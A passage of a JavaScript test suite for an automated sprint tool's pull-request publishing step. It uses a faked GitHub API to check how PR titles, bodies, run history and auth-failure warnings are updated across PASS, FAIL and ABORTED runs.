    state.exec = (cmd) => {
        const method = /^curl -sS -X (\w+)/.exec(cmd)[1];
        state.calls.push(method);
        if (method === 'POST') {
            const p = staged.json(cmd);
            if (state.pr) return respond(422, { message: 'Validation Failed', errors: [{ message: 'A pull request already exists for acme:feat/x.' }] });
            state.pr = { number: 42, title: p.title, body: p.body };
            return respond(201, { number: 42, html_url: 'https://github.com/acme/widgets/pull/42' });
        }
        if (method === 'GET') {
            const list = state.pr ? [{ number: state.pr.number, title: state.pr.title, body: state.pr.body, html_url: 'https://github.com/acme/widgets/pull/42' }] : [];
            return respond(200, list);
        }
        if (method === 'PATCH') {
            if (state.failUpdate > 0) {
                state.failUpdate -= 1;
                return respond(401, { message: 'Bad credentials' });
            }
            const p = staged.json(cmd);
            state.pr = { ...state.pr, title: p.title, body: p.body };
            return respond(200, { number: 42, html_url: 'https://github.com/acme/widgets/pull/42' });
        }
        throw new Error(`unexpected method ${method}`);
    };
    state.callTool = async (name, toolArgs) => {
        if (name === 'member_detail') return { content: [{ text: JSON.stringify({ vcsProvider: 'github', os: 'linux', shell: '', folder: TEST_MEMBER_FOLDER }) }] };
        if (name === 'send_files') return staged.record(toolArgs);
        if (name === 'provision_vcs_auth') return { content: [{ text: 'ok' }], structuredContent: { ok: true, expiresAt: null } };
        if (name === 'credential_store_list') return { content: [{ text: '[]' }] };
        if (name === 'vcs_credential_exec') return state.exec(toolArgs.command);
        throw new Error(`unexpected tool ${name}`);
    };
    return state;
}

const remoteCommand = async (cmd) => (cmd === 'git remote get-url origin'
    ? { ok: true, output: 'https://github.com/acme/widgets.git', error: null }
    : { ok: true, output: '', error: null });

async function publish({ gh, verdict, notes, runId, member, costAnalysis, mergeAssessment }) {
    const logs = [];
    const result = await runPublishPrPhase({
        phase: () => {},
        log: (m) => logs.push(m),
        command: remoteCommand,
        args: { callTool: gh.callTool, run_id: runId },
        validated: { branch: 'feat/x', baseBranch: 'main', goal: 'Ship X', runId },
        targetIssues: [],
        backlogMember: member,
        finalCycleLabel: '1',
        gitSync: { pushGitAfter: async () => {}, syncBeadsAfter: async () => {} },
        getMemberForRole: () => member,
        finalVerdictResult: mergeAssessment ? { verdict, notes, merge_assessment: mergeAssessment } : { verdict, notes },
        costAnalysis,
    });
    return { result, logs };
}

describe('Publish PR: a relaunch rewrites the existing PR for the new verdict', () => {
    test('FAIL -> PASS: title and body updated, the FAIL run kept under Previous runs', async () => {
        const gh = fakeGitHub();
        await publish({ gh, verdict: 'FAIL', notes: 'Gate failed:\n- bead 1 open', runId: 'run-1', member: 'pub-fail-pass' });
        assert.equal(gh.pr.title, 'fleet-sprint [FAIL]: feat/x');
        const { logs } = await publish({ gh, verdict: 'PASS', notes: 'All good.\n- verified', runId: 'run-2', member: 'pub-fail-pass' });
        assert.deepEqual(gh.calls, ['POST', 'POST', 'GET', 'PATCH']);
        assert.equal(gh.pr.title, 'fleet-sprint [PASS]: feat/x');
        assert.ok(gh.pr.body.startsWith('<!-- fleet-sprint:pr-block v1 -->\n## Sprint verdict: PASS'));
        assert.ok(gh.pr.body.includes('All good.\n- verified'));
        assert.ok(!gh.pr.body.includes('bead 1 open'), 'the old run\'s notes are replaced, not appended');
        assert.deepEqual(parseRunHistory(gh.pr.body).map((e) => `${e.run}:${e.verdict}`), ['run-2:PASS', 'run-1:FAIL']);
        assert.ok(logs.some((m) => m.includes('already exists') && m.includes('updated its fleet block') && m.includes('(PASS)')), JSON.stringify(logs));
    });

    test('a raised PR logs its URL and "<sprint-branch> -> <base-branch>"; the update line names both too', async () => {
        const gh = fakeGitHub();
        const first = await publish({ gh, verdict: 'PASS', notes: 'ok', runId: 'run-log-1', member: 'pub-log' });
        // Matched as a whole token (ends at whitespace, a period or the line end), not a substring.
        const PR_URL_TOKEN = /(^|\s)https:\/\/github\.com\/acme\/widgets\/pull\/42(\s|\.|$)/;
        assert.ok(first.logs.some((m) => PR_URL_TOKEN.test(m) && m.includes('feat/x -> main')), JSON.stringify(first.logs));
        const second = await publish({ gh, verdict: 'PASS', notes: 'ok', runId: 'run-log-2', member: 'pub-log' });
        assert.ok(second.logs.some((m) => m.includes('already exists') && m.includes('feat/x') && m.includes("-> 'main'")), JSON.stringify(second.logs));
    });

    test('the Harvest cost block reaches the created PR body', async () => {
        const gh = fakeGitHub();
        await publish({ gh, verdict: 'PASS', notes: 'ok', runId: 'run-c', member: 'pub-cost', costAnalysis: 'Tracked spend (priced dispatches only): $2.5000.' });
        assert.ok(gh.pr.body.includes('### Cost\n\n```\nTracked spend (priced dispatches only): $2.5000.\n```'), gh.pr.body);
    });

    test('PASS -> FAIL: the stale PASS title is replaced too', async () => {
        const gh = fakeGitHub();
        await publish({ gh, verdict: 'PASS', notes: 'fine', runId: 'run-a', member: 'pub-pass-fail' });
        await publish({ gh, verdict: 'FAIL', notes: 'regressed', runId: 'run-b', member: 'pub-pass-fail' });
        assert.equal(gh.pr.title, 'fleet-sprint [FAIL]: feat/x');
        assert.ok(gh.pr.body.startsWith('<!-- fleet-sprint:pr-block v1 -->\n## Sprint verdict: FAIL'));
        assert.deepEqual(parseRunHistory(gh.pr.body).map((e) => e.verdict), ['FAIL', 'PASS']);
    });

    test('a pre-format PR (no history marker) is rewritten cleanly with fresh history', async () => {
        const gh = fakeGitHub({ existing: { title: 'fleet-sprint [ABORTED]: feat/x', body: 'Automated sprint ABORTED.\n\nError code: X' } });
        await publish({ gh, verdict: 'PASS', notes: 'ok', runId: 'run-9', member: 'pub-legacy' });
        assert.equal(gh.pr.title, 'fleet-sprint [PASS]: feat/x');
        assert.deepEqual(parseRunHistory(gh.pr.body).map((e) => e.run), ['run-9']);
        assert.ok(!gh.pr.body.includes('Previous runs'));
    });

    test('an update that fails twice with auth errors self-heals once then degrades loudly (WARNING), never throws', async () => {
        const gh = fakeGitHub({ existing: { title: 'fleet-sprint [FAIL]: feat/x', body: '' }, failUpdateOnce: 2 });
        const { result, logs } = await publish({ gh, verdict: 'PASS', notes: 'ok', runId: 'run-3', member: 'pub-auth' });
        assert.deepEqual(result, { pushed: true });
        assert.deepEqual(gh.calls, ['POST', 'GET', 'PATCH', 'PATCH']);
        assert.equal(gh.pr.title, 'fleet-sprint [FAIL]: feat/x', 'the PR is left as it was');
        assert.ok(logs.some((m) => m.includes('auth-classified failure') && m.includes('update-pull-request')), JSON.stringify(logs));
        assert.ok(logs.some((m) => m.includes('WARNING') && m.includes('could NOT be updated') && m.includes('HTTP 401')), JSON.stringify(logs));
    });

    test('a single auth failure on the update self-heals and the retry lands', async () => {
        const gh = fakeGitHub({ existing: { title: 'fleet-sprint [FAIL]: feat/x', body: '' }, failUpdateOnce: 1 });
        await publish({ gh, verdict: 'PASS', notes: 'ok', runId: 'run-4', member: 'pub-auth-heal' });
        assert.deepEqual(gh.calls, ['POST', 'GET', 'PATCH', 'PATCH']);
        assert.equal(gh.pr.title, 'fleet-sprint [PASS]: feat/x');
    });
});

// The [ABORTED] PR path (finalizeAbort) shares the same update hook.
function abortCommand() {
    return async (cmd, opts = {}) => {
        const out = (output) => (opts.failSoft ? { ok: true, output, error: null } : output);
        if (/^git fetch origin\b/.test(cmd)) return out('');
        if (/^git rev-list --count\b/.test(cmd)) return out('2');
        if (/^git push\b/.test(cmd)) return out('To mock-remote');
        if (/^git remote get-url origin\b/.test(cmd)) return out('https://github.com/acme/widgets.git');
        throw new Error(`abortCommand: unexpected command '${cmd}'`);
    };
}

async function abortRun({ gh, member }) {
    const logs = [];
    const result = await finalizeAbort({
        error: new SprintPlanRejectedError('Plan rejected after 3 rounds', { notes: null }),
        branch: 'feat/x', baseBranch: 'main', member, command: abortCommand(),
        log: (m) => logs.push(m), callTool: gh.callTool, runId: 'run-abort',
    });
    return { result, logs };
}

describe('finalizeAbort: an abort on a branch with an existing PR rewrites it as ABORTED', () => {
    test('PASS -> ABORTED: title and body updated, the PASS run kept in history', async () => {
        const gh = fakeGitHub();
        await publish({ gh, verdict: 'PASS', notes: 'fine', runId: 'run-ok', member: 'abort-upd' });
        const { result, logs } = await abortRun({ gh, member: 'abort-upd' });
        assert.equal(result.reason, 'already-exists');
        assert.deepEqual(gh.calls, ['POST', 'POST', 'GET', 'PATCH']);
        assert.equal(gh.pr.title, 'fleet-sprint [ABORTED]: feat/x');
        assert.ok(gh.pr.body.startsWith('<!-- fleet-sprint:pr-block v1 -->\n## Sprint verdict: ABORTED'));
        assert.ok(gh.pr.body.includes('### Abort details') && gh.pr.body.includes('- Error code: SPRINT_PLAN_REJECTED'));
        assert.deepEqual(parseRunHistory(gh.pr.body).map((e) => `${e.run}:${e.verdict}`), ['run-abort:ABORTED', 'run-ok:PASS']);
        assert.ok(logs.some((m) => m.includes('updated the existing PR') && m.includes('(ABORTED)')), JSON.stringify(logs));
    });

    test('an update failure logs a WARNING, leaves the PR as it was and never throws', async () => {
        const gh = fakeGitHub({ existing: { title: 'fleet-sprint [PASS]: feat/x', body: 'old' } });
        const origExec = gh.exec;
        gh.exec = (cmd) => (/-X PATCH/.test(cmd)
            ? { content: [{ text: '' }], structuredContent: { ok: true, reason: 'ok', exitCode: 0, stdout: `${JSON.stringify({ message: 'Server Error' })}\n500`, stderr: '' } }
            : origExec(cmd));
        const { result, logs } = await abortRun({ gh, member: 'abort-warn' });
        assert.equal(result.reason, 'already-exists');
        assert.equal(result.pushed, true);
        assert.equal(gh.pr.title, 'fleet-sprint [PASS]: feat/x');
        assert.ok(logs.some((m) => m.includes('WARNING') && m.includes('could NOT update the existing PR') && m.includes('HTTP 500')), JSON.stringify(logs));
    });
});

describe('raiseVcsPrForMember updateExisting contract', () => {
    test('no open PR found on the already-exists path -> updated:false with a cause, still ok', async () => {
        const gh = fakeGitHub({ existing: { title: 'x', body: '' } });
        const origExec = gh.exec;
        gh.exec = (cmd) => (/-X GET/.test(cmd) ? { content: [{ text: '' }], structuredContent: { ok: true, reason: 'ok', exitCode: 0, stdout: '[]\n200', stderr: '' } } : origExec(cmd));
        const { ApraFleet } = await import('@apralabs/apra-fleet-client');
        const res = await raiseVcsPrForMember({
            fleetApi: new ApraFleet({ callTool: gh.callTool }), command: remoteCommand, member: 'raise-none-found',
            base: 'main', head: 'feat/x', title: 'T', body: 'B', logPrefix: 'test',
            remoteUrlOverride: 'https://github.com/acme/widgets.git',
            updateExisting: () => ({ title: 'T2', body: 'B2' }),
        });
        assert.equal(res.ok, true);
        assert.equal(res.alreadyExists, true);
        assert.equal(res.updated, false);
        assert.match(res.updateError, /no open pull request found for 'feat\/x' -> 'main'/);
    });
});

describe('PR body: one-line pointer to the sprint analysis, never its text', () => {
    test('exactly one pointer line, under 200 chars, and a long analysis fixture is not embedded', async () => {
        const buildSprintPrBody = buildSprintPrBodyParts;
        const longAnalysis = 'ANALYSIS-SENTINEL '.repeat(2000);
        const common = { verdict: 'PASS', goal: 'Ship X', branch: 'feat/x', baseBranch: 'main', runId: 'run-ap', now: new Date('2026-01-01T00:00:00Z'), notes: 'All good.', details: [null, null], setAside: [], waited: [] };
        // The analysis is never a builder input; a body assembled while a long analysis exists elsewhere must not carry it.
        const body = buildSprintPrBody({ ...common, analysis: longAnalysis }).body;
        assert.ok(!body.includes('ANALYSIS-SENTINEL'));
        assert.equal(body.split('\n').filter((l) => l === ANALYSIS_POINTER_LINE).length, 1);
        assert.equal(body.split('\n').filter((l) => /\*\*Analysis:\*\*/.test(l)).length, 1);
        assert.ok(ANALYSIS_POINTER_LINE.length < 200);
        assert.ok(ANALYSIS_POINTER_LINE.includes('analysis'));
    });
});
